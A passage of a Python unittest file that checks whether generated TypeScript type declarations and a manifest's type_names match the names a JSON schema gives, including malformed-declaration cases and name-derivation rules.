            ("  | Array--;", grammar),
            ("export type Authored = Tag-Tag;", grammar),
            ("export type Object = string;\n  x: --Object", "declares Object, which the schema does not give"),
        ):
            with self.subTest(line=line):
                saved = (self.generated / "types.ts").read_text()
                self.edit("types.ts", lambda t: t + line + "\n")
                self.assertTrue(any(why in p for p in generated_problems(self.contract)), (why, generated_problems(self.contract)))
                (self.generated / "types.ts").write_text(saved)
        # a minus sign directly before a digit is a negative number literal
        self.assertEqual(types_problems("types.ts", "export type N = -1 | -20;\n", {"N"}), [])

    def test_type_names_come_from_the_schema_and_not_from_the_manifest(self):
        expected, problems = expected_type_names(self.contract)
        self.assertEqual(problems, [])
        files, names, _ = manifest_names(self.generated)
        self.assertEqual(expected, names)
        self.assertGreater(len(expected), 370)
        # a consistent edit of types.ts and the manifest that adds a name the schema does not give
        self.edit("types.ts", lambda t: t + "export type Object = string;\n")
        doc = json.loads((self.generated / MANIFEST).read_text())
        doc["type_names"] = sorted(doc["type_names"] + ["Object"])
        (self.generated / MANIFEST).write_text(json.dumps(doc, indent=2) + "\n")
        self.assertEqual(manifest_names(self.generated)[2], [])
        self.assertEqual(types_problems("types.ts", (self.generated / "types.ts").read_text(), manifest_names(self.generated)[1]), [])  # the pinned check alone is satisfied
        self.assert_problem("manifest.json: type_names differ from the names the schema gives: extra ['Object'], missing []")
        self.assert_problem("types.ts line")  # and the declaration itself is not one the schema gives
        # a name removed from both
        self.restore("types.ts")
        doc["type_names"] = [n for n in doc["type_names"] if n not in ("Object", "Addr")]
        (self.generated / MANIFEST).write_text(json.dumps(doc, indent=2) + "\n")
        self.assert_problem("missing ['Addr']")

    def test_the_derivation_prefixes_the_file_stem_where_two_files_define_one_key(self):
        scratch = Path(self.scratch.name) / "derive"
        (scratch / "schema").mkdir(parents=True)
        index = {"files": [{"path": "a.schema.json", "id": "x"}, {"path": "b.schema.json", "id": "y"}, {"path": "unicode-policy.json", "id": None}]}
        (scratch / "schema" / "index.json").write_text(json.dumps(index))
        (scratch / "schema" / "a.schema.json").write_text(json.dumps({"$defs": {"foo_bar": {}, "x": {}, "Cap": {}}}))
        (scratch / "schema" / "b.schema.json").write_text(json.dumps({"$defs": {"foo_bar": {}, "req_one_two": {}}}))
        names, problems = expected_type_names(scratch)
        self.assertEqual(problems, [])
        self.assertEqual(names, FIXED_TYPE_NAMES | {"AFooBar", "BFooBar", "X", "Cap", "ReqOneTwo"})
        (scratch / "schema" / "b.schema.json").write_text("not json")
        self.assertIn("cannot derive the type names", expected_type_names(scratch)[1][0])
        (scratch / "schema" / "index.json").unlink()
        self.assertIn("cannot derive the type names", expected_type_names(scratch)[1][0])
        self.assertEqual((pascal("authored_label_r_n"), pascal("a__b"), pascal("Authored")), ("AuthoredLabelRN", "AB", "Authored"))

    def test_head_names_are_pinned_to_the_manifest(self):
        self.edit("types.ts", lambda t: t + "export type Extra = string;\n")
        self.assert_problem("declares Extra, which the schema does not give")
        self.restore("types.ts")
        self.edit("types.ts", lambda t: t.replace("export type Addr =", "export type Addr_ =", 1))
        self.assert_problem("the schema gives Addr, which is not declared")
        self.restore("types.ts")
        for bad in ('"type_names": ["a"]', '"type_names": ["B", "A"]', '"type_names": "x"'):
            with self.subTest(bad=bad):
                self.edit(MANIFEST, lambda t: re.sub(r'"type_names": \[.*\]', bad, t, flags=re.S))
                self.assert_problem("type_names")
                self.restore(MANIFEST)

    def test_ucs2length_must_be_beside_generated_not_in_it(self):
        (self.contract / "ucs2length.ts").unlink()
        self.assert_problem("ucs2length.ts: missing from contract/")


if __name__ == "__main__":
    unittest.main()
